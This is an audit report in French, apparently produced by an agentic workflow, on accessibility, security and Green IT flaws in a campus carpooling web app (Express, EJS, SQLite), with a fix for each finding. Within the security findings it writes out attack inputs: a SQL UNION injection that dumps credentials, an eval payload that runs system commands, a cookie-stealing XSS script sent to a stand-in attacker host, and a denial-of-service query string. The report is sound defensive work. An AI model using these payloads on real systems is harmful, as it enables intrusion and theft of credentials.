# Rapport d'audit — `audit-finale`

> Généré par le workflow agentique **audit-agents** le 04/12/2026. Périmètre : 20 fichiers, ~2921 tokens de code source (hors dépendances et code généré).

## Synthèse

Covoit'Campus (Express, EJS, SQLite) est l'application de covoiturage du campus de Beaulieu. En l'état, elle n'est pas déployable : exécution de code et injection SQL sans compte, base de données téléchargeable, secrets commités, réservation inopérante pour tous et 6,65 Mo d'images sur l'accueil.

**Actions les plus urgentes**
1. Supprimer `eval(req.query.filtre)` au profit d'une liste blanche de filtres et paramétrer la requête de recherche par ville.
2. Ne servir que `public/`, sortir `covoit.db` de la racine web, révoquer la clé de géocodage et le secret de session, puis purger `.env` de l'historique.
3. Échapper les commentaires (`<%= c.texte %>`) et passer le cookie de session en `httpOnly`, `secure` et `sameSite`.

**Quick wins (moins d'une heure chacun)**
- Accessibilité : ajouter `lang="fr"`, `alt=""` sur les avatars et `title` sur l'iframe, et retirer `outline: 0`.
- Green IT : supprimer Leaflet et la carte masquée, l'appel de géocodage inutilisé et le polling de 2 s.

## Tableau de bord

| Axe | 🔴 Critique | 🟠 Majeure | 🟡 Mineure | Total |
|---|:-:|:-:|:-:|:-:|
| Accessibilité | 3 | 7 | 5 | **15** |
| Sécurité | 5 | 6 | 6 | **17** |
| Green IT | 0 | 7 | 6 | **13** |
| **Total** | **8** | **20** | **17** | **45** |

## À corriger en priorité

| # | Sévérité | Constat | Où |
|---|---|---|---|
| [SEC-01](#sec-01) | 🔴 Critique | Secrets réels commités dans .env (clé d'API « live » de géocodage, secret de session) et secret de session codé en dur dans server.js | `.env:2-3` |
| [SEC-02](#sec-02) | 🔴 Critique | Injection SQL par le paramètre « ville » de la recherche de trajets (GET /) | `routes/trajets.js:16-18` |
| [SEC-03](#sec-03) | 🔴 Critique | Exécution de code arbitraire côté serveur via eval(req.query.filtre) (GET /) | `routes/trajets.js:22-24` |
| [SEC-04](#sec-04) | 🔴 Critique | Racine du dépôt servie en statique : base SQLite covoit.db et code source téléchargeables | `server.js:12` |
| [SEC-05](#sec-05) | 🔴 Critique | XSS stockée dans les commentaires de trajet (<%- c.texte %>), publiables sans compte | `views/trajet.ejs:19-22` |
| [A11Y-01](#a11y-01) | 🔴 Critique | Réservation impossible pour tous : « Réserver » appelle POST /api/reserver/:id, route absente du serveur, et l'échec est masqué par un rechargement | `public/js/carte.js:17-19` |
| [A11Y-02](#a11y-02) | 🔴 Critique | Échec de connexion signalé uniquement par une barre rouge vide, sans texte | `views/index.ejs:18-20` |
| [A11Y-03](#a11y-03) | 🔴 Critique | Places libres ou prises indiquées uniquement par des pastilles de couleur vides, mises à jour sans annonce | `views/trajet.ejs:7-12` |
| [SEC-06](#sec-06) | 🟠 Majeure | Dépendances figées sur des versions vulnérables (express, ejs, sqlite3, axios, moment) | `package.json:12-16` |
| [SEC-07](#sec-07) | 🟠 Majeure | IDOR : POST /compte/:id/profil modifie le profil de n'importe quel membre | `routes/compte.js:27-30` |

## Échelle de sévérité

- **🔴 Critique** : exploitable ou bloquant tout de suite (secret exposé, injection, contenu inaccessible à une catégorie d'utilisateurs). À corriger avant toute mise en production.
- **🟠 Majeure** : risque ou surcoût réel et fréquent, à corriger dans le sprint.
- **🟡 Mineure** : bonne pratique non respectée, impact limité ; à planifier.

## 1. Accessibilité

### A11Y-01
**🔴 Critique — Réservation impossible pour tous : « Réserver » appelle POST /api/reserver/:id, route absente du serveur, et l'échec est masqué par un rechargement**

- **Où** : `public/js/carte.js:17-19`
- **Autres occurrences** : `views/trajet.ejs:14`, `routes/trajets.js:51`, `db.js:10`
- **Référentiel** : WCAG 3.3.1, 4.1.3 / RGAA 7.5, 11.10 — anomalie fonctionnelle bloquante (hors axe, retenue à titre exceptionnel)
- **Problème** : Aucune route ne répond à POST /api/reserver/:id : routes/trajets.js ne déclare que GET /, GET /trajet/:id, POST /trajet/:id/commentaire et GET /api/places/:id, et routes/compte.js est monté sous /compte. Express répond 404, mais fetch() résout quand même sa promesse et la page est rechargée comme si de rien n'était ; la table reservations (db.js l. 10) n'est jamais alimentée. Le parcours principal du service (réserver une place) est donc impossible pour tous les utilisateurs, et l'échec n'est signalé à personne, ni visuellement ni aux technologies d'assistance. Signalé hors axe par deux auditeurs et confirmé par la relecture.

```js
function reserver(id) {
  fetch("/api/reserver/" + id, { method: "POST" }).then(function () { location.reload(); });
}
```

**Correction** : Créer la route côté serveur, par exemple dans routes/trajets.js :
router.post("/trajet/:id/reservation", function (req, res, next) {
  if (!req.session.membre) return res.redirect("/");
  db.run("UPDATE trajets SET places = places - 1 WHERE id = ? AND places > 0", [req.params.id], function (err) {
    if (err) return next(err);
    if (this.changes === 0) return res.redirect("/trajet/" + req.params.id + "?resa=complet");
    db.run("INSERT INTO reservations (trajet_id, passager_id) VALUES (?, ?)", [req.params.id, req.session.membre.id], function (err2) {
      if (err2) return next(err2);
      res.redirect("/trajet/" + req.params.id + "?resa=ok");
    });
  });
});
Côté client, vérifier la réponse au lieu de recharger aveuglément (if (!r.ok) afficher un message en role="alert"), ou utiliser le formulaire proposé dans le constat sur le lien « Réserver ». Afficher le résultat dans un message role="status" / role="alert".

### A11Y-02
**🔴 Critique — Échec de connexion signalé uniquement par une barre rouge vide, sans texte**

- **Où** : `views/index.ejs:18-20`
- **Autres occurrences** : `public/css/style.css:79`
- **Référentiel** : RGAA 11.10, 3.1 / WCAG 3.3.1, 1.4.1, 4.1.3
- **Problème** : Quand l'identifiant ou le mot de passe est faux, la page affiche seulement un paragraphe vide stylé en barre rouge de 4px (.message-erreur { height: 4px; background: #e53935; }). L'erreur n'est transmise que par la couleur : les personnes aveugles n'en ont aucune connaissance, les daltoniens ne la distinguent pas, et personne ne sait quel champ corriger. De plus la barre est placée loin du formulaire de connexion. Sévérité relevée à « critique » par la relecture : l'information d'échec est totalement absente pour les utilisateurs de lecteur d'écran (contenu inaccessible à une catégorie d'utilisateurs).

```html
  <% if (typeof erreur !== "undefined" && erreur) { %>
    <p class="message-erreur"></p>
  <% } %>
```

**Correction** : Afficher un message texte explicite, annoncé et placé près du formulaire :
<p class="message-erreur" role="alert" id="erreur-connexion">Connexion impossible : e-mail ou mot de passe incorrect.</p>
Lier les champs au message (aria-describedby="erreur-connexion" et aria-invalid="true") et remplacer le style par un texte lisible :
.message-erreur { color: #b71c1c; border-left: 4px solid #e53935; padding-left: .5rem; }

### A11Y-03
**🔴 Critique — Places libres ou prises indiquées uniquement par des pastilles de couleur vides, mises à jour sans annonce**

- **Où** : `views/trajet.ejs:7-12`
- **Autres occurrences** : `public/css/style.css:57`, `public/css/style.css:61`, `public/js/carte.js:12`
- **Référentiel** : RGAA 3.1, 3.3, 7.5 / WCAG 1.4.1, 1.1.1, 1.4.11, 4.1.3
- **Problème** : Le nombre de places disponibles n'est rendu que par des <span> vides colorés en vert (#4caf50) ou rouge (#e53935). Un lecteur d'écran n'annonce rien après « Places : », les personnes daltoniennes (rouge/vert, contraste entre les deux de 1,5:1) ne distinguent pas libre de pris, et la pastille verte n'a que 2,78:1 de contraste avec le fond blanc (seuil 3:1 pour les éléments graphiques). La mise à jour automatique toutes les 2 secondes (carte.js) change les couleurs sans aucune annonce. L'information clé pour décider de réserver est donc inaccessible. Sévérité relevée à « critique » par la relecture : l'information est totalement absente pour les utilisateurs de lecteur d'écran. Le même polling est signalé en Green IT pour son coût en requêtes ; ici l'impact porte sur l'absence d'annonce des mises à jour.

```html
  <p>Places :</p>
  <div class="places" id="places" data-trajet="<%= trajet.id %>">
    <% for (let i = 0; i < 4; i++) { %>
      <span class="<%= i < trajet.places ? 'place libre' : 'place prise' %>"></span>
    <% } %>
  </div>
```

**Correction** : Donner l'information en texte et garder les pastilles comme simple illustration :
<p id="places" data-trajet="<%= trajet.id %>" aria-live="polite">Places disponibles : <span class="nb-places"><%= trajet.places %></span> sur 4</p>
<div class="places" aria-hidden="true">…pastilles…</div>
Dans carte.js, mettre à jour le texte .nb-places (n'annoncer que si la valeur change). Différencier les pastilles autrement que par la couleur (pastille pleine / contour vide, ou icône) et assombrir le vert (#2e7d32).

### A11Y-04
**🟠 Majeure — Indicateur de focus supprimé sur tous les liens et boutons, sans style de remplacement**

- **Où** : `public/css/style.css:73-77`
- **Référentiel** : RGAA 10.7 / WCAG 2.4.7
- **Problème** : Le contour de focus est retiré sur tous les <a>, <button> et le lien « Réserver », et aucune autre règle (:focus-visible, bordure, fond) ne le remplace. Une personne qui navigue au clavier ne voit plus où elle se trouve : elle ne peut pas savoir quel lien de navigation, quel bouton « Rechercher », « Connexion » ou « Publier » est actif avant de valider.

```css
button:focus,
.bouton:focus,
a:focus {
  outline: 0;
}
```

**Correction** : Supprimer la règle et définir un focus visible et contrasté :
a:focus-visible,
button:focus-visible,
.bouton:focus-visible {
  outline: 3px solid #1b5e20;
  outline-offset: 2px;
}
.entete nav a:focus-visible { outline-color: #fff; }

### A11Y-05
**🟠 Majeure — Contraste insuffisant du bouton « Réserver » : texte blanc sur vert clair (2,1:1)**

- **Où** : `public/css/style.css:65-71`
- **Autres occurrences** : `views/trajet.ejs:14`
- **Référentiel** : RGAA 3.2 / WCAG 1.4.3
- **Problème** : Le texte #fff sur fond #8bc34a atteint un ratio de 2,1:1, très en dessous du minimum de 4,5:1 (et même de 3:1 pour du gros texte). Le libellé de l'action principale de la page trajet est difficilement lisible pour les personnes malvoyantes, daltoniennes ou sur un écran en plein soleil.

```css
.bouton {
  display: inline-block;
  padding: 0.6rem 1.2rem;
  background: #8bc34a;
  color: #fff;
  text-decoration: none;
```

**Correction** : Assombrir le fond pour atteindre au moins 4,5:1, par exemple la couleur de l'en-tête :
.bouton {
  background: #2e7d32; /* #fff sur #2e7d32 = 5,1:1 */
  color: #fff;
}

### A11Y-06
**🟠 Majeure — Détails des trajets (date, prix, conducteur) en gris clair #a8a8a8 sur blanc (2,38:1)**

- **Où** : `public/css/style.css:44-47`
- **Autres occurrences** : `views/index.ejs:28`
- **Référentiel** : RGAA 3.2 / WCAG 1.4.3
- **Problème** : Le paragraphe .details porte les informations essentielles de chaque trajet (date, prix, prénom, téléphone) en petit corps (0,8rem) avec un contraste de 2,38:1 sur le fond blanc de la page, sous le seuil de 3:1. Les personnes malvoyantes ou âgées ne peuvent pas lire l'heure ni le prix pour choisir un trajet.

```css
.details {
  color: #a8a8a8;
  font-size: 0.8rem;
}
```

**Correction** : Utiliser un gris suffisamment foncé et un corps lisible :
.details {
  color: #595959; /* 7:1 sur #fff */
  font-size: 0.9rem;
}

### A11Y-07
**🟠 Majeure — Avatars des conducteurs dans la liste des trajets sans attribut alt**

- **Où** : `views/index.ejs:25`
- **Référentiel** : RGAA 1.2 / WCAG 1.1.1
- **Problème** : L'image n'a pas d'attribut alt : pour chaque trajet de la liste, les lecteurs d'écran lisent à la place le nom du fichier (« membre-1.png »…), ce qui pollue la restitution et ralentit fortement le parcours de la liste. L'image n'est ni déclarée décorative ni dotée d'une alternative.

```html
        <img src="/public/img/avatars/<%= t.avatar %>" class="avatar">
```

**Correction** : Le prénom du conducteur figurant déjà dans le texte voisin, déclarer l'image décorative (comme c'est déjà fait dans views/trajet.ejs) :
<img src="/public/img/avatars/<%= t.avatar %>" alt="" class="avatar">

### A11Y-08
**🟠 Majeure — Champs du formulaire de recherche (ville, filtre) sans étiquette**

- **Où** : `views/index.ejs:9`
- **Autres occurrences** : `views/index.ejs:10`
- **Référentiel** : RGAA 11.1 / WCAG 1.3.1, 3.3.2, 4.1.2
- **Problème** : Le champ ville n'a qu'un placeholder, qui disparaît dès la saisie (et n'est pas restitué de façon fiable par toutes les aides techniques) ; la liste déroulante n'a aucun nom accessible. Un utilisateur de lecteur d'écran entend « zone de saisie » et « liste déroulante » sans savoir à quoi elles servent, et les personnes avec troubles cognitifs perdent la consigne une fois le champ rempli.

```html
    <input type="text" name="ville" value="<%= ville %>" placeholder="Ville de départ">
    <select name="filtre">
```

**Correction** : Ajouter des labels visibles associés par for/id :
<label for="ville">Ville de départ</label>
<input type="text" id="ville" name="ville" value="<%= ville %>" autocomplete="address-level2">
<label for="filtre">Filtrer les trajets</label>
<select id="filtre" name="filtre">…</select>
Optionnellement, ajouter role="search" sur le <form>.

### A11Y-09
**🟠 Majeure — Liens de navigation de l'en-tête réduits à une icône Font Awesome, sans intitulé accessible**

- **Où** : `views/partials/entete.ejs:16-17`
- **Référentiel** : RGAA 6.2 / WCAG 2.4.4, 4.1.2
- **Problème** : Les deux liens de la navigation principale (trajets, compte) ne contiennent qu'une icône de police, sans texte, sans aria-label ni texte masqué. Un lecteur d'écran annonce « lien » suivi de l'URL ou rien du tout : l'accès à la page « Mon compte » est impossible à identifier pour les personnes aveugles, et la commande vocale (« cliquer sur Compte ») ne fonctionne pas. Ce gabarit est inclus sur toutes les pages.

```html
      <a href="/"><i class="fa-solid fa-car"></i></a>
      <a href="/compte"><i class="fa-solid fa-user"></i></a>
```

**Correction** : Donner un intitulé texte aux liens et masquer l'icône aux aides techniques :
<a href="/"><i class="fa-solid fa-car" aria-hidden="true"></i> Trajets</a>
<a href="/compte"><i class="fa-solid fa-user" aria-hidden="true"></i> Mon compte</a>
Si le texte ne doit pas être visible, utiliser une classe de texte masqué (sr-only) plutôt que rien, ou aria-label="Mon compte" sur le <a>. Ajouter aussi aria-label="Navigation principale" sur le <nav>.

### A11Y-10
**🟠 Majeure — Langue de la page non déclarée sur l'élément <html> du gabarit commun**

- **Où** : `views/partials/entete.ejs:2`
- **Référentiel** : RGAA 8.3 / WCAG 3.1.1
- **Problème** : Sans attribut lang, les lecteurs d'écran utilisent la langue par défaut de leur synthèse vocale : un utilisateur configuré en anglais entendra le contenu français prononcé avec une voix anglaise, rendant les pages (toutes issues de ce gabarit) difficilement compréhensibles. La traduction automatique et la césure sont aussi affectées.

```html
<html>
```

**Correction** : <html lang="fr">

### A11Y-11
**🟡 Mineure — Hiérarchie de titres sautée sur l'accueil : h1 puis h3 pour chaque trajet**

- **Où** : `views/index.ejs:27`
- **Référentiel** : RGAA 9.1 / WCAG 1.3.1
- **Problème** : Après le h1 « Partagez la route jusqu'au campus » (ligne 5), les trajets sont titrés en h3 sans h2 parent ; le h2 « Se connecter » n'arrive qu'ensuite. La structure restituée par la liste des titres d'un lecteur d'écran est incohérente et la liste des résultats n'a pas de titre de section.

```html
          <h3><%= t.depart %> → <%= t.arrivee %></h3>
```

**Correction** : Ajouter un titre de section avant la liste et descendre d'un seul niveau :
<h2>Trajets disponibles</h2>
<ul class="trajets">…
  <h3><%= t.depart %> → <%= t.arrivee %></h3>

### A11Y-12
**🟡 Mineure — Liens « Voir » répétés pour chaque trajet, non compréhensibles hors contexte**

- **Où** : `views/index.ejs:29`
- **Référentiel** : RGAA 6.1 / WCAG 2.4.4
- **Problème** : Chaque trajet de la liste génère un lien « Voir » identique. Dans la liste des liens d'un lecteur d'écran, l'utilisateur obtient une suite de « Voir, Voir, Voir » sans savoir quel trajet chacun ouvre.

```html
          <a href="/trajet/<%= t.id %>">Voir</a>
```

**Correction** : Rendre l'intitulé explicite, en texte visible ou complété par du texte masqué :
<a href="/trajet/<%= t.id %>">Voir le trajet <%= t.depart %> → <%= t.arrivee %></a>
ou <a href="/trajet/<%= t.id %>">Voir<span class="sr-only"> le trajet <%= t.depart %> → <%= t.arrivee %></span></a>

### A11Y-13
**🟡 Mineure — Titre de page <title> identique sur toutes les pages, y compris la fiche trajet**

- **Où** : `views/partials/entete.ejs:6`
- **Autres occurrences** : `views/trajet.ejs:1`
- **Référentiel** : RGAA 8.6 / WCAG 2.4.2
- **Problème** : Le titre est figé dans le gabarit commun : l'accueil et chaque fiche trajet portent le même titre « Covoit'Campus ». Les utilisateurs de lecteur d'écran (premier élément annoncé au chargement) et ceux qui ont plusieurs onglets ouverts ne peuvent pas identifier la page ni le trajet consulté.

```html
  <title>Covoit'Campus</title>
```

**Correction** : Passer le titre en variable du gabarit :
<title><%= typeof titre !== "undefined" ? titre + " – " : "" %>Covoit'Campus</title>
et, dans la route, res.render("trajet", { titre: "Trajet " + trajet.depart + " → " + trajet.arrivee, … }).

### A11Y-14
**🟡 Mineure — Action « Réserver » codée comme un lien href="#" au lieu d'un bouton, sans retour de confirmation**

- **Où** : `views/trajet.ejs:14`
- **Autres occurrences** : `public/js/carte.js:18`
- **Référentiel** : RGAA 7.1, 7.5 / WCAG 4.1.2, 4.1.3
- **Problème** : Un lien est utilisé pour déclencher une action : il est annoncé « lien » (laissant croire à une navigation), ne s'active pas avec la touche Espace comme un bouton, et sans JavaScript il ne fait rien. Après le clic, la page est rechargée sans message de statut : un utilisateur de lecteur d'écran n'a aucun retour sur le résultat. La route appelée n'existe pas côté serveur : voir le constat critique dédié sur la réservation impossible.

```html
  <a href="#" class="bouton" onclick="reserver(<%= trajet.id %>); return false;">Réserver</a>
```

**Correction** : Une fois la route de réservation créée (voir constat dédié), utiliser un vrai bouton dans un formulaire, fonctionnel sans JavaScript :
<form method="post" action="/trajet/<%= trajet.id %>/reservation">
  <button type="submit" class="bouton">Réserver une place</button>
</form>
Puis, après redirection, afficher <p role="status">Votre place est réservée.</p> (ou le message d'erreur en role="alert").

### A11Y-15
**🟡 Mineure — Carte OpenStreetMap intégrée dans un iframe sans attribut title**

- **Où** : `views/trajet.ejs:16`
- **Référentiel** : RGAA 2.1 / WCAG 4.1.2
- **Problème** : Le cadre n'a pas de titre : un lecteur d'écran annonce « cadre » sans indiquer son contenu, et l'utilisateur doit y entrer pour comprendre qu'il s'agit d'une carte, puis réussir à en ressortir au clavier.

```html
  <iframe src="https://www.openstreetmap.org/export/embed.html?bbox=-1.66,48.10,-1.62,48.13" width="100%" height="300"></iframe>
```

**Correction** : <iframe title="Carte du secteur du campus de Beaulieu (OpenStreetMap)" src="https://www.openstreetmap.org/export/embed.html?bbox=-1.66,48.10,-1.62,48.13" width="100%" height="300"></iframe>
Idéalement, donner aussi le lieu de départ et d'arrivée en texte (déjà présent dans le h1) et un lien « Ouvrir la carte dans OpenStreetMap ».

## 2. Sécurité

### SEC-01
**🔴 Critique — Secrets réels commités dans .env (clé d'API « live » de géocodage, secret de session) et secret de session codé en dur dans server.js**

- **Où** : `.env:2-3`
- **Autres occurrences** : `server.js:14`, `.gitignore:1`
- **Référentiel** : OWASP A07:2021 – Défaillances d'identification et d'authentification
- **Problème** : Le fichier .env est suivi par git (commit « Version initiale ») et .gitignore n'exclut que node_modules/. Quiconque a accès au dépôt ou à son historique récupère la clé GEOCODAGE_CLE (préfixe indiquant une clé « live », donc de production) et l'utilise à vos frais ou épuise le quota. Le secret de session est en plus faible et devinable (nom du projet + année) et identique à la valeur par défaut codée en dur dans server.js ligne 14 : il permet de signer des identifiants de session arbitraires (fixation de session) et reste actif même si .env est retiré.

```ini
SESSION_SECRET=covo****
GEOCODAGE_CLE=gk_l****
```

**Correction** : 1) Révoquer la clé de géocodage et changer le secret de session ; 2) purger .env de l'historique (git filter-repo --path .env --invert-paths) ; 3) ajouter .env à .gitignore et committer un .env.example aux valeurs factices ; 4) supprimer la valeur par défaut et refuser de démarrer sans secret :
if (!process.env.SESSION_SECRET) throw new Error("SESSION_SECRET manquant");
secret: process.env.SESSION_SECRET, // 32 octets aléatoires : crypto.randomBytes(32).toString("hex")

### SEC-02
**🔴 Critique — Injection SQL par le paramètre « ville » de la recherche de trajets (GET /)**

- **Où** : `routes/trajets.js:16-18`
- **Autres occurrences** : `routes/trajets.js:19`
- **Référentiel** : OWASP A03:2021 – Injection
- **Problème** : req.query.ville est concaténé tel quel dans la requête SQL, sans authentification ni validation. Un visiteur anonyme envoie GET /?ville=' UNION SELECT id,1,email,mot_de_passe,'2024-01-01',1,1,prenom,jeton_reinit,email,avatar FROM membres-- (11 colonnes, comme t.* + 4) : la page d'accueil affiche alors, à la place des trajets, l'e-mail et l'empreinte SHA-1 du mot de passe de chaque membre (titre « depart → arrivee ») et son jeton de réinitialisation (à la place du téléphone). Il peut aussi lire toute la base et, combiné au paramètre « filtre », injecter une ligne pour garantir l'exécution de l'eval (voir constat suivant).

```js
  const ville = req.query.ville || "";
  const sql = "SELECT t.*, m.prenom, m.telephone, m.email, m.avatar FROM trajets t JOIN membres m ON m.id = t.conducteur_id " +
    "WHERE t.depart LIKE '%" + ville + "%' ORDER BY t.date";
```

**Correction** : Requête paramétrée et liste de colonnes minimale :
const ville = String(req.query.ville || "").slice(0, 80);
const sql = "SELECT t.*, m.prenom, m.avatar FROM trajets t JOIN membres m ON m.id = t.conducteur_id WHERE t.depart LIKE ? ORDER BY t.date";
db.all(sql, ["%" + ville + "%"], function (err, lignes) { ... });

### SEC-03
**🔴 Critique — Exécution de code arbitraire côté serveur via eval(req.query.filtre) (GET /)**

- **Où** : `routes/trajets.js:22-24`
- **Autres occurrences** : `views/index.ejs:12`, `views/index.ejs:13`
- **Référentiel** : OWASP A03:2021 – Injection
- **Problème** : Le paramètre de requête « filtre » est évalué comme du JavaScript pour chaque trajet, sans compte. Le formulaire (views/index.ejs) envoie même du code (« trajet.prix <= 3 ») comme valeur. Un attaquant envoie GET /?filtre=require('child_process').execSync('id > public/x.txt') (require est dans la portée du module) puis lit /public/x.txt : exécution de commandes système avec les droits du processus Node, lecture de process.env (clé d'API, secret de session), prise de contrôle du serveur. Si la table est vide, l'injection SQL du paramètre « ville » permet de fabriquer une ligne pour déclencher l'eval. Le scanner proposait « majeure » : relevé à « critique » (RCE à distance sans compte).

```js
    if (req.query.filtre) {
      liste = lignes.filter(function (trajet) { return eval(req.query.filtre); });
    }
```

**Correction** : Supprimer eval et utiliser une liste blanche de filtres nommés :
const FILTRES = { "prix-max-3": t => t.prix <= 3, "places-min-2": t => t.places >= 2 };
const f = FILTRES[req.query.filtre];
if (f) liste = lignes.filter(f);
et dans views/index.ejs : <option value="prix-max-3">, <option value="places-min-2">.

### SEC-04
**🔴 Critique — Racine du dépôt servie en statique : base SQLite covoit.db et code source téléchargeables**

- **Où** : `server.js:12`
- **Autres occurrences** : `db.js:3`
- **Référentiel** : OWASP A05:2021 – Mauvaise configuration de sécurité
- **Problème** : express.static(__dirname) publie tout le dossier du projet. La base est créée à ./covoit.db (db.js ligne 3), donc à la racine servie quand l'application est lancée par npm start. Un visiteur anonyme télécharge GET /covoit.db et obtient toute la table membres (e-mails, téléphones, empreintes SHA-1 des mots de passe, jetons de réinitialisation), ainsi que /routes/compte.js, /package.json, etc. Le fichier .env et le dossier .git ne sont pas servis (fichiers commençant par un point ignorés par défaut par serve-static), mais leur contenu reste exposé par le dépôt lui-même (voir constat sur les secrets).

```js
app.use(express.static(__dirname));
```

**Correction** : Ne servir que le dossier public, et placer la base hors de la racine web :
const path = require("path");
app.use("/public", express.static(path.join(__dirname, "public"), { index: false }));
// db.js : new sqlite3.Database(process.env.DB_PATH || path.join(__dirname, "data", "covoit.db"))
(les vues référencent déjà /public/..., les chemins restent valides).

### SEC-05
**🔴 Critique — XSS stockée dans les commentaires de trajet (<%- c.texte %>), publiables sans compte**

- **Où** : `views/trajet.ejs:19-22`
- **Autres occurrences** : `routes/trajets.js:44`
- **Référentiel** : OWASP A03:2021 – Injection
- **Problème** : POST /trajet/:id/commentaire enregistre req.body.texte sans authentification ni filtrage, puis la vue l'affiche sans échappement. Un anonyme publie texte=<script>fetch('https://attaquant.example/?c='+document.cookie)</script> : chaque visiteur de la page du trajet exécute le script, et comme le cookie de session n'est pas HttpOnly (server.js ligne 17), l'attaquant récupère connect.sid et usurpe la session des membres connectés. Le champ auteur, lui, est bien échappé (<%= %>) mais librement choisi (usurpation de nom). Sévérité relevée à « critique » par la relecture : injection exploitable immédiatement, sans compte, contre tous les visiteurs de la page.

```ejs
  <% commentaires.forEach(function (c) { %>
    <div class="commentaire">
      <strong><%= c.auteur %></strong>
      <p><%- c.texte %></p>
```

**Correction** : Échapper la sortie : <p><%= c.texte %></p>. Si une mise en forme est voulue, assainir à l'enregistrement (sanitize-html avec une liste blanche de balises). Exiger une session pour commenter et prendre l'auteur depuis req.session.membre. Ajouter une Content-Security-Policy (voir constat sur les en-têtes).

### SEC-06
**🟠 Majeure — Dépendances figées sur des versions vulnérables (express, ejs, sqlite3, axios, moment)**

- **Où** : `package.json:12-16`
- **Autres occurrences** : `package.json:10`
- **Référentiel** : OWASP A06:2021 – Composants vulnérables et obsolètes
- **Problème** : Versions vérifiées dans les plages vulnérables. express 4.17.1 embarque qs 6.7.0 (CVE-2022-24999 : GET /?a[__proto__]b&a[__proto__]&a[length]=100000000 bloque le processus, sans compte) et body-parser 1.19.0 (CVE-2024-45590 : déni de service sur express.urlencoded({ extended: true }), utilisé en server.js ligne 11), plus CVE-2024-29041 et CVE-2024-43796 sur res.redirect. sqlite3 5.0.2 (CVE-2022-43441, < 5.1.5) : un paramètre lié de type objet peut faire planter ou détourner le binding ; ici req.body.* et req.params.id sont liés directement et extended: true permet d'envoyer des objets (auteur[x]=y). ejs 3.1.6 (CVE-2022-29078, < 3.1.7 ; CVE-2024-33883, < 3.1.10) : non exploitable en l'état car res.render ne reçoit jamais req.query, mais vulnérable dès qu'il le recevra. axios 0.27.2 : CVE-2023-45857 (fuite du jeton XSRF, côté navigateur, faible impact ici — le scanner la présente à tort comme une SSRF) et CVE-2025-27152 (< 0.30.0, SSRF avec URL absolue ; URL fixe ici). moment 2.29.3 : CVE-2022-31129 (ReDoS, corrigée en 2.29.4) ; bibliothèque en maintenance. Pas de package-lock.json : les dépendances transitives ne sont pas figées.

```json
    "ejs": "3.1.6",
    "express": "4.17.1",
    "express-session": "1.17.0",
    "moment": "2.29.3",
    "sqlite3": "5.0.2"
```

**Correction** : Mettre à jour puis committer le lockfile : express ≥ 4.21.2 (ou 5.x), ejs ≥ 3.1.10, sqlite3 ≥ 5.1.7, axios dernière 1.x, moment ≥ 2.29.4 (ou migration vers date-fns / Intl.DateTimeFormat). Exécuter npm audit en CI. Passer express.urlencoded({ extended: false }) et valider le type des champs (voir constat A04).

### SEC-07
**🟠 Majeure — IDOR : POST /compte/:id/profil modifie le profil de n'importe quel membre**

- **Où** : `routes/compte.js:27-30`
- **Référentiel** : OWASP A01:2021 – Contrôle d'accès défaillant
- **Problème** : La route vérifie seulement qu'une session existe, puis met à jour le membre dont l'id est dans l'URL. Un membre connecté (id 5) envoie POST /compte/1/profil avec telephone=06XXXXXXXX : le téléphone du conducteur 1, affiché publiquement sur la liste des trajets, devient celui de l'attaquant, qui reçoit les appels des passagers (fraude, harcèlement). En itérant les id, il réécrit tous les profils.

```js
router.post("/:id/profil", function (req, res, next) {
  if (!req.session.membre) return res.redirect("/");
  db.run("UPDATE membres SET prenom = ?, telephone = ? WHERE id = ?",
    [req.body.prenom, req.body.telephone, req.params.id], function (err) {
```

**Correction** : Ignorer l'id d'URL et utiliser celui de la session :
router.post("/profil", exigerConnexion, function (req, res, next) {
  db.run("UPDATE membres SET prenom = ?, telephone = ? WHERE id = ?",
    [req.body.prenom, req.body.telephone, req.session.membre.id], ...);
});
(ou renvoyer 403 si Number(req.params.id) !== req.session.membre.id).

### SEC-08
**🟠 Majeure — Mots de passe hachés en SHA-1 sans sel ni facteur de coût**

- **Où** : `routes/compte.js:7-9`
- **Autres occurrences** : `routes/compte.js:12`
- **Référentiel** : OWASP A02:2021 – Défaillances cryptographiques
- **Problème** : Les empreintes sont du SHA-1 brut : deux mots de passe identiques donnent la même empreinte et un GPU teste des milliards de candidats par seconde (ou une table arc-en-ciel suffit). Or ces empreintes sont récupérables sans compte via /covoit.db ou l'injection SQL : l'attaquant retrouve la plupart des mots de passe en clair, réutilisables sur l'ENT universitaire puisque le login est l'e-mail universitaire.

```js
function hacher(mdp) {
  return crypto.createHash("sha1").update(mdp).digest("hex");
}
```

**Correction** : Utiliser argon2id ou bcrypt et vérifier après lecture par e-mail :
const argon2 = require("argon2");
// inscription : const hash = await argon2.hash(mdp);
db.get("SELECT * FROM membres WHERE email = ?", [email], async (err, membre) => {
  const ok = membre && await argon2.verify(membre.mot_de_passe, String(req.body.mdp));
});
Prévoir une migration (rehachage à la prochaine connexion réussie).

### SEC-09
**🟠 Majeure — Session non régénérée à la connexion (fixation de session), sans expiration ni déconnexion, contenant l'empreinte du mot de passe**

- **Où** : `routes/compte.js:15-17`
- **Autres occurrences** : `server.js:16`, `server.js:21`
- **Référentiel** : OWASP A07:2021 – Défaillances d'identification et d'authentification
- **Problème** : L'identifiant de session créé avant authentification (saveUninitialized: true) est conservé après la connexion. Un attaquant qui obtient un sid valide en visitant le site et l'implante dans le navigateur de la victime (XSS, sous-domaine, poste partagé — ou en le signant lui-même avec le secret commité) récupère la session une fois la victime connectée. Aucune expiration (maxAge absent) ni route de déconnexion. La ligne complète du membre (mot_de_passe, jeton_reinit) est stockée en session et copiée dans res.locals pour toutes les vues.

```js
      if (!membre) return res.status(401).render("index", { trajets: [], ville: "", erreur: true });
      req.session.membre = membre;
      res.redirect("/");
```

**Correction** : req.session.regenerate(function (err) {
  if (err) return next(err);
  req.session.membre = { id: membre.id, prenom: membre.prenom };
  res.redirect("/");
});
Ajouter cookie.maxAge, une route POST /compte/deconnexion (req.session.destroy) et rolling: true si besoin.

### SEC-10
**🟠 Majeure — Cookie de session sans HttpOnly, Secure ni SameSite, et formulaires POST sans jeton CSRF**

- **Où** : `server.js:13-18`
- **Autres occurrences** : `routes/compte.js:27`, `routes/trajets.js:44`
- **Référentiel** : OWASP A05:2021 – Mauvaise configuration de sécurité
